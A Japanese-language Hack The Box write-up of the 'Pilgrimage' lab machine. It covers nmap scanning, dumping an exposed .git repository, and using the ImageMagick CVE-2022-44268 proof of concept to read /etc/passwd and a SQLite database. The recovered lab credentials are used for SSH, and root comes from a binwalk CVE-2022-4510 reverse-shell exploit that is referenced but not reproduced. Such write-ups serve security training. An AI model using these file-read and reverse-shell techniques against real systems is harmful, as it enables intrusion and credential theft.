# Machine - Pilgrimage

Linux

サービスで使っているコマンド(imagemagic, binwalk)の脆弱性を付く問題。
サービス構築にコマンドを使っていると、そこを突くこともできるという学び。

## port scan

git リポジトリがあるみたい。


```text
┌──(kali㉿kali)-[~/htb/pilgrimage]
└─$ nmap  -Pn -p- --min-rate 5000 -oN nmapall.txt pilgrimage.htb   
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2023-08-12 05:33 EDT
Nmap scan report for pilgrimage.htb (10.10.11.219)
Host is up (0.28s latency).
Not shown: 65449 filtered ports, 84 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 38.12 seconds


┌──(kali㉿kali)-[~/htb/pilgrimage]
└─$ nmap  -sV -sC -Pn -p 22,80  pilgrimage.htb 
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2023-08-12 07:03 EDT
Nmap scan report for pilgrimage.htb (10.10.11.219)
Host is up (0.29s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 20:be:60:d2:95:f6:28:c1:b7:e9:e8:17:06:f1:68:f3 (RSA)
|   256 0e:b6:a6:a8:c9:9b:41:73:74:6e:70:18:0d:5f:e0:af (ECDSA)
|_  256 d1:4e:29:3c:70:86:69:b4:d7:2c:c8:0b:48:6e:98:04 (ED25519)
80/tcp open  http    nginx 1.18.0
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-git: 
|   10.10.11.219:80/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|_    Last commit message: Pilgrimage image shrinking service initial commit. # Please ...
|_http-server-header: nginx/1.18.0
|_http-title: Pilgrimage - Shrink Your Images
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.04 seconds
                                                              


UDP
$ sudo nmap -sU -top-ports 20 sau.htb
PORT      STATE         SERVICE
53/udp    closed        domain
67/udp    open|filtered dhcps
68/udp    open|filtered dhcpc
69/udp    closed        tftp
123/udp   closed        ntp
135/udp   closed        msrpc
137/udp   open|filtered netbios-ns
138/udp   closed        netbios-dgm
139/udp   closed        netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   closed        isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   closed        ipp
1434/udp  closed        ms-sql-m
1900/udp  closed        upnp
4500/udp  closed        nat-t-ike
49152/udp closed        unknown
```


## Access

### HTTPにアクセスする

画像をアップロードすると、圧縮してリンクを生成するサービスのようだ。
サーバ側はPHPで実装されている。

ファイルをアップロードして、リバースシェルを取れないか試したい。

## gitクローン

[git-dumper](https://github.com/arthaud/git-dumper)でクローンできる。


```
┌──(kali㉿kali)-[~/htb/pilgrimage]   
└─$ git-dumper http://pilgrimage.htb/.git src     
```

中のコードを見ると、image magicで指定サイズにconvertしているコードになっている。

image magicの実行ファイルもあった。

```
┌──(kali㉿kali)-[~/htb/pilgrimage/src]
└─$ ./magick --version
Version: ImageMagick 7.1.0-49 beta Q16-HDRI x86_64 c243c9281:20220911 https://imagemagick.org
Copyright: (C) 1999 ImageMagick Studio LLC
License: https://imagemagick.org/script/license.php
Features: Cipher DPC HDRI OpenMP(4.5) 
Delegates (built-in): bzlib djvu fontconfig freetype jbig jng jpeg lcms lqr lzma openexr png raqm tiff webp x xml zlib
Compiler: gcc (7.5)
```

# CVE-2022-44268

- CVE-2022-44268: ImageMagick 7.1.0-49 is vulnerable to Information Disclosure. When it parses a PNG image (e.g., for resize), the resulting image could have embedded the content of an arbitrary remote file (if the ImageMagick binary has permissions to read it).
https://www.metabaseq.com/imagemagick-zero-days/

PoCは下記にあった。このスクリプトでpngを生成して、
サーバ上でconvertさせると、任意のファイルを読み出しできるとのこと。
https://github.com/voidz0r/CVE-2022-44268

上記githubのreadmeの通り、下記でpngファイルを生成して、
サイトにアップロードした。

```
cargo run "/etc/passwd"
```

変換後の画像をダウンロードして、identifyを掛けた。

```
identify -verbose program/64d7757bda41c.png

726f6f743a783a303a303a726f6f743a2f726f6f743a2f62696e2f626173680a6461656d
6f6e3a783a313a313a6461656d6f6e3a2f7573722f7362696e3a2f7573722f7362696e2f
6e6f6c6f67696e0a62696e3a783a323a323a62696e3a2f62696e3a2f7573722f7362696e
2f6e6f6c6f67696e0a7379733a783a333a333a7379733a2f6465763a2f7573722f736269
6e2f6e6f6c6f67696e0a73796e633a783a343a36353533343a73796e633a2f62696e3a2f
62696e2f73796e630a67616d65733a783a353a36303a67616d65733a2f7573722f67616d
65733a2f7573722f7362696e2f6e6f6c6f67696e0a6d616e3a783a363a31323a6d616e3a
2f7661722f63616368652f6d616e3a2f7573722f7362696e2f6e6f6c6f67696e0a6c703a
783a373a373a6c703a2f7661722f73706f6f6c2f6c70643a2f7573722f7362696e2f6e6f
6c6f67696e0a6d61696c3a783a383a383a6d61696c3a2f7661722f6d61696c3a2f757372
2f7362696e2f6e6f6c6f67696e0a6e6577733a783a393a393a6e6577733a2f7661722f73
706f6f6c2f6e6577733a2f7573722f7362696e2f6e6f6c6f67696e0a757563703a783a31
303a31303a757563703a2f7661722f73706f6f6c2f757563703a2f7573722f7362696e2f
6e6f6c6f67696e0a70726f78793a783a31333a31333a70726f78793a2f62696e3a2f7573
722f7362696e2f6e6f6c6f67696e0a7777772d646174613a783a33333a33333a7777772d
646174613a2f7661722f7777773a2f7573722f7362696e2f6e6f6c6f67696e0a6261636b
75703a783a33343a33343a6261636b75703a2f7661722f6261636b7570733a2f7573722f
7362696e2f6e6f6c6f67696e0a6c6973743a783a33383a33383a4d61696c696e67204c69
7374204d616e616765723a2f7661722f6c6973743a2f7573722f7362696e2f6e6f6c6f67
696e0a6972633a783a33393a33393a697263643a2f72756e2f697263643a2f7573722f73
62696e2f6e6f6c6f67696e0a676e6174733a783a34313a34313a476e617473204275672d
5265706f7274696e672053797374656d202861646d696e293a2f7661722f6c69622f676e
6174733a2f7573722f7362696e2f6e6f6c6f67696e0a6e6f626f64793a783a3635353334
3a36353533343a6e6f626f64793a2f6e6f6e6578697374656e743a2f7573722f7362696e
2f6e6f6c6f67696e0a5f6170743a783a3130303a36353533343a3a2f6e6f6e6578697374
656e743a2f7573722f7362696e2f6e6f6c6f67696e0a73797374656d642d6e6574776f72
6b3a783a3130313a3130323a73797374656d64204e6574776f726b204d616e6167656d65
6e742c2c2c3a2f72756e2f73797374656d643a2f7573722f7362696e2f6e6f6c6f67696e
0a73797374656d642d7265736f6c76653a783a3130323a3130333a73797374656d642052
65736f6c7665722c2c2c3a2f72756e2f73797374656d643a2f7573722f7362696e2f6e6f
6c6f67696e0a6d6573736167656275733a783a3130333a3130393a3a2f6e6f6e65786973
74656e743a2f7573722f7362696e2f6e6f6c6f67696e0a73797374656d642d74696d6573
796e633a783a3130343a3131303a73797374656d642054696d652053796e6368726f6e69
7a6174696f6e2c2c2c3a2f72756e2f73797374656d643a2f7573722f7362696e2f6e6f6c
6f67696e0a656d696c793a783a313030303a313030303a656d696c792c2c2c3a2f686f6d
652f656d696c793a2f62696e2f626173680a73797374656d642d636f726564756d703a78
3a3939393a3939393a73797374656d6420436f72652044756d7065723a2f3a2f7573722f
7362696e2f6e6f6c6f67696e0a737368643a783a3130353a36353533343a3a2f72756e2f
737368643a2f7573722f7362696e2f6e6f6c6f67696e0a5f6c617572656c3a783a393938
3a3939383a3a2f7661722f6c6f672f6c617572656c3a2f62696e2f66616c73650a
```

[CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Hex('Auto')&input=NzI2ZjZmNzQzYTc4M2EzMDNhMzAzYTcyNmY2Zjc0M2EyZjcyNmY2Zjc0M2EyZjYyNjk2ZTJmNjI2MTczNjgwYTY0NjE2NTZkCjZmNmUzYTc4M2EzMTNhMzEzYTY0NjE2NTZkNmY2ZTNhMmY3NTczNzIyZjczNjI2OTZlM2EyZjc1NzM3MjJmNzM2MjY5NmUyZgo2ZTZmNmM2ZjY3Njk2ZTBhNjI2OTZlM2E3ODNhMzIzYTMyM2E2MjY5NmUzYTJmNjI2OTZlM2EyZjc1NzM3MjJmNzM2MjY5NmUKMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3OTczM2E3ODNhMzMzYTMzM2E3Mzc5NzMzYTJmNjQ2NTc2M2EyZjc1NzM3MjJmNzM2MjY5CjZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3OTZlNjMzYTc4M2EzNDNhMzYzNTM1MzMzNDNhNzM3OTZlNjMzYTJmNjI2OTZlM2EyZgo2MjY5NmUyZjczNzk2ZTYzMGE2NzYxNmQ2NTczM2E3ODNhMzUzYTM2MzAzYTY3NjE2ZDY1NzMzYTJmNzU3MzcyMmY2NzYxNmQKNjU3MzNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNmQ2MTZlM2E3ODNhMzYzYTMxMzIzYTZkNjE2ZTNhCjJmNzY2MTcyMmY2MzYxNjM2ODY1MmY2ZDYxNmUzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTZjNzAzYQo3ODNhMzczYTM3M2E2YzcwM2EyZjc2NjE3MjJmNzM3MDZmNmY2YzJmNmM3MDY0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmYKNmM2ZjY3Njk2ZTBhNmQ2MTY5NmMzYTc4M2EzODNhMzgzYTZkNjE2OTZjM2EyZjc2NjE3MjJmNmQ2MTY5NmMzYTJmNzU3MzcyCjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE2ZTY1Nzc3MzNhNzgzYTM5M2EzOTNhNmU2NTc3NzMzYTJmNzY2MTcyMmY3Mwo3MDZmNmY2YzJmNmU2NTc3NzMzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTc1NzU2MzcwM2E3ODNhMzEKMzAzYTMxMzAzYTc1NzU2MzcwM2EyZjc2NjE3MjJmNzM3MDZmNmY2YzJmNzU3NTYzNzAzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmCjZlNmY2YzZmNjc2OTZlMGE3MDcyNmY3ODc5M2E3ODNhMzEzMzNhMzEzMzNhNzA3MjZmNzg3OTNhMmY2MjY5NmUzYTJmNzU3Mwo3MjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE3Nzc3NzcyZDY0NjE3NDYxM2E3ODNhMzMzMzNhMzMzMzNhNzc3Nzc3MmQKNjQ2MTc0NjEzYTJmNzY2MTcyMmY3Nzc3NzczYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTYyNjE2MzZiCjc1NzAzYTc4M2EzMzM0M2EzMzM0M2E2MjYxNjM2Yjc1NzAzYTJmNzY2MTcyMmY2MjYxNjM2Yjc1NzA3MzNhMmY3NTczNzIyZgo3MzYyNjk2ZTJmNmU2ZjZjNmY2NzY5NmUwYTZjNjk3Mzc0M2E3ODNhMzMzODNhMzMzODNhNGQ2MTY5NmM2OTZlNjcyMDRjNjkKNzM3NDIwNGQ2MTZlNjE2NzY1NzIzYTJmNzY2MTcyMmY2YzY5NzM3NDNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3CjY5NmUwYTY5NzI2MzNhNzgzYTMzMzkzYTMzMzkzYTY5NzI2MzY0M2EyZjcyNzU2ZTJmNjk3MjYzNjQzYTJmNzU3MzcyMmY3Mwo2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE2NzZlNjE3NDczM2E3ODNhMzQzMTNhMzQzMTNhNDc2ZTYxNzQ3MzIwNDI3NTY3MmQKNTI2NTcwNmY3Mjc0Njk2ZTY3MjA1Mzc5NzM3NDY1NmQyMDI4NjE2NDZkNjk2ZTI5M2EyZjc2NjE3MjJmNmM2OTYyMmY2NzZlCjYxNzQ3MzNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNmU2ZjYyNmY2NDc5M2E3ODNhMzYzNTM1MzMzNAozYTM2MzUzNTMzMzQzYTZlNmY2MjZmNjQ3OTNhMmY2ZTZmNmU2NTc4Njk3Mzc0NjU2ZTc0M2EyZjc1NzM3MjJmNzM2MjY5NmUKMmY2ZTZmNmM2ZjY3Njk2ZTBhNWY2MTcwNzQzYTc4M2EzMTMwMzAzYTM2MzUzNTMzMzQzYTNhMmY2ZTZmNmU2NTc4Njk3Mzc0CjY1NmU3NDNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3OTczNzQ2NTZkNjQyZDZlNjU3NDc3NmY3Mgo2YjNhNzgzYTMxMzAzMTNhMzEzMDMyM2E3Mzc5NzM3NDY1NmQ2NDIwNGU2NTc0Nzc2ZjcyNmIyMDRkNjE2ZTYxNjc2NTZkNjUKNmU3NDJjMmMyYzNhMmY3Mjc1NmUyZjczNzk3Mzc0NjU2ZDY0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlCjBhNzM3OTczNzQ2NTZkNjQyZDcyNjU3MzZmNmM3NjY1M2E3ODNhMzEzMDMyM2EzMTMwMzMzYTczNzk3Mzc0NjU2ZDY0MjA1Mgo2NTczNmY2Yzc2NjU3MjJjMmMyYzNhMmY3Mjc1NmUyZjczNzk3Mzc0NjU2ZDY0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmYKNmM2ZjY3Njk2ZTBhNmQ2NTczNzM2MTY3NjU2Mjc1NzMzYTc4M2EzMTMwMzMzYTMxMzAzOTNhM2EyZjZlNmY2ZTY1Nzg2OTczCjc0NjU2ZTc0M2EyZjc1NzM3MjJmNzM2MjY5NmUyZjZlNmY2YzZmNjc2OTZlMGE3Mzc5NzM3NDY1NmQ2NDJkNzQ2OTZkNjU3Mwo3OTZlNjMzYTc4M2EzMTMwMzQzYTMxMzEzMDNhNzM3OTczNzQ2NTZkNjQyMDU0Njk2ZDY1MjA1Mzc5NmU2MzY4NzI2ZjZlNjkKN2E2MTc0Njk2ZjZlMmMyYzJjM2EyZjcyNzU2ZTJmNzM3OTczNzQ2NTZkNjQzYTJmNzU3MzcyMmY3MzYyNjk2ZTJmNmU2ZjZjCjZmNjc2OTZlMGE2NTZkNjk2Yzc5M2E3ODNhMzEzMDMwMzAzYTMxMzAzMDMwM2E2NTZkNjk2Yzc5MmMyYzJjM2EyZjY4NmY2ZAo2NTJmNjU2ZDY5NmM3OTNhMmY2MjY5NmUyZjYyNjE3MzY4MGE3Mzc5NzM3NDY1NmQ2NDJkNjM2ZjcyNjU2NDc1NmQ3MDNhNzgKM2EzOTM5MzkzYTM5MzkzOTNhNzM3OTczNzQ2NTZkNjQyMDQzNmY3MjY1MjA0NDc1NmQ3MDY1NzIzYTJmM2EyZjc1NzM3MjJmCjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNzM3MzY4NjQzYTc4M2EzMTMwMzUzYTM2MzUzNTMzMzQzYTNhMmY3Mjc1NmUyZgo3MzczNjg2NDNhMmY3NTczNzIyZjczNjI2OTZlMmY2ZTZmNmM2ZjY3Njk2ZTBhNWY2YzYxNzU3MjY1NmMzYTc4M2EzOTM5MzgKM2EzOTM5MzgzYTNhMmY3NjYxNzIyZjZjNmY2NzJmNmM2MTc1NzI2NTZjM2EyZjYyNjk2ZTJmNjY2MTZjNzM2NTBh) でFrom Hexで変換した結果、
いい感じに読み取れている。

root, emily の２アカウントあるみたいだ。

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:103:109::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:104:110:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
emily:x:1000:1000:emily,,,:/home/emily:/bin/bash
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
_laurel:x:998:998::/var/log/laurel:/bin/false
```

login.phpをみると、
/var/db/pilgrimage がDBのバイナリイメージみたいだ。
このファイルの中身を取得してみる。

```php
  $db = new PDO('sqlite:/var/db/pilgrimage');                
  $stmt = $db->prepare("SELECT * FROM users WHERE username = ? and password = ?");    
  $stmt->execute(array($username,$password));    
```

再度、同じ方法で画像を作って、変換後の画像を解析する。
```
┌──(kali㉿kali)-[~/htb/pilgrimage/CVE-2022-44268]   
└─$ cargo run "/var/db/pilgrimage" 

┌──(kali㉿kali)-[~/htb/pilgrimage]
└─$ identify -verbose conv_db.png 
```

emily/abigchonkyboi123 という組み合わせであることがわかった。
## Foothold

### SSHでアクセス

emily/abigchonkyboi123　でログインできた。

```
┌──(kali㉿kali)-[~]
└─$ ssh pilgrimage.htb -l emily                                                                                                                                                     255 ⨯
emily@pilgrimage.htb's password: 
Linux pilgrimage 5.10.0-23-amd64 #1 SMP Debian 5.10.179-1 (2023-05-12) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sun Aug 13 04:24:28 2023 from 10.10.14.56
emily@pilgrimage:~$ ls
binwalk_exploit.png  user.txt
```
## 管理者権限を取得

### 散策

/usr/sbin/malwarescan.sh 変なスクリプト発見

```victim

emily@pilgrimage:~$ ps aux
root         624  0.0  0.0   6816  2924 ?        Ss   04:13   0:00 /bin/bash /usr/sbin/malwarescan.sh

emily@pilgrimage:~$ sudo -l
[sudo] password for emily: 
Sorry, user emily may not run sudo on pilgrimage.

emily@pilgrimage:~$ env
SHELL=/bin/bash
LANGUAGE=en_AU:en
PWD=/home/emily
LOGNAME=emily
XDG_SESSION_TYPE=tty
MOTD_SHOWN=pam
HOME=/home/emily
LANG=en_AU.UTF-8
LS_COLORS=rs=0:di=01;34:ln=01;36:mh=00:pi=40;33:so=01;35:do=01;35:bd=40;33;01:cd=40;33;01:or=40;31;01:mi=00:su=37;41:sg=30;43:ca=30;41:tw=30;42:ow=34;42:st=37;44:ex=01;32:*.tar=01;31:*.tgz=01;31:*.arc=01;31:*.arj=01;31:*.taz=01;31:*.lha=01;31:*.lz4=01;31:*.lzh=01;31:*.lzma=01;31:*.tlz=01;31:*.txz=01;31:*.tzo=01;31:*.t7z=01;31:*.zip=01;31:*.z=01;31:*.dz=01;31:*.gz=01;31:*.lrz=01;31:*.lz=01;31:*.lzo=01;31:*.xz=01;31:*.zst=01;31:*.tzst=01;31:*.bz2=01;31:*.bz=01;31:*.tbz=01;31:*.tbz2=01;31:*.tz=01;31:*.deb=01;31:*.rpm=01;31:*.jar=01;31:*.war=01;31:*.ear=01;31:*.sar=01;31:*.rar=01;31:*.alz=01;31:*.ace=01;31:*.zoo=01;31:*.cpio=01;31:*.7z=01;31:*.rz=01;31:*.cab=01;31:*.wim=01;31:*.swm=01;31:*.dwm=01;31:*.esd=01;31:*.jpg=01;35:*.jpeg=01;35:*.mjpg=01;35:*.mjpeg=01;35:*.gif=01;35:*.bmp=01;35:*.pbm=01;35:*.pgm=01;35:*.ppm=01;35:*.tga=01;35:*.xbm=01;35:*.xpm=01;35:*.tif=01;35:*.tiff=01;35:*.png=01;35:*.svg=01;35:*.svgz=01;35:*.mng=01;35:*.pcx=01;35:*.mov=01;35:*.mpg=01;35:*.mpeg=01;35:*.m2v=01;35:*.mkv=01;35:*.webm=01;35:*.webp=01;35:*.ogm=01;35:*.mp4=01;35:*.m4v=01;35:*.mp4v=01;35:*.vob=01;35:*.qt=01;35:*.nuv=01;35:*.wmv=01;35:*.asf=01;35:*.rm=01;35:*.rmvb=01;35:*.flc=01;35:*.avi=01;35:*.fli=01;35:*.flv=01;35:*.gl=01;35:*.dl=01;35:*.xcf=01;35:*.xwd=01;35:*.yuv=01;35:*.cgm=01;35:*.emf=01;35:*.ogv=01;35:*.ogx=01;35:*.aac=00;36:*.au=00;36:*.flac=00;36:*.m4a=00;36:*.mid=00;36:*.midi=00;36:*.mka=00;36:*.mp3=00;36:*.mpc=00;36:*.ogg=00;36:*.ra=00;36:*.wav=00;36:*.oga=00;36:*.opus=00;36:*.spx=00;36:*.xspf=00;36:
SSH_CONNECTION=10.10.14.8 47774 10.10.11.219 22
XDG_SESSION_CLASS=user
TERM=tmux-256color
USER=emily
SHLVL=1
XDG_SESSION_ID=28
XDG_RUNTIME_DIR=/run/user/1000
SSH_CLIENT=10.10.14.8 47774 22
PATH=/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games
SSH_TTY=/dev/pts/0
_=/usr/bin/env
```

/var/www/pilgrimage.htb/shrunk/にアップロードしたファイルをbinwalkでチェックするスクリプトみたいだ。

```sh
emily@pilgrimage:~$ cat /usr/sbin/malwarescan.sh
#!/bin/bash

blacklist=("Executable script" "Microsoft executable")

/usr/bin/inotifywait -m -e create /var/www/pilgrimage.htb/shrunk/ | while read FILE; do
        filename="/var/www/pilgrimage.htb/shrunk/$(/usr/bin/echo "$FILE" | /usr/bin/tail -n 1 | /usr/bin/sed -n -e 's/^.*CREATE //p')"
        binout="$(/usr/local/bin/binwalk -e "$filename")"
        for banned in "${blacklist[@]}"; do
                if [[ "$binout" == *"$banned"* ]]; then
                        /usr/bin/rm "$filename"
                        break
                fi
        done
done

emily@pilgrimage:~$ binwalk
Binwalk v2.3.2           
Craig Heffner, ReFirmLabs
https://github.com/ReFirmLabs/binwalk    
```

Binwalk v2.3.2には、CVE-2022-4510でRCEできるとのこと。

https://www.exploit-db.com/exploits/51249

上記スクリプトで画像にリバースシェルのコードを含ませて、
/var/www/pilgrimage.htb/shrunk/　にファイルを置くことで、root権限のシェルが取れた。
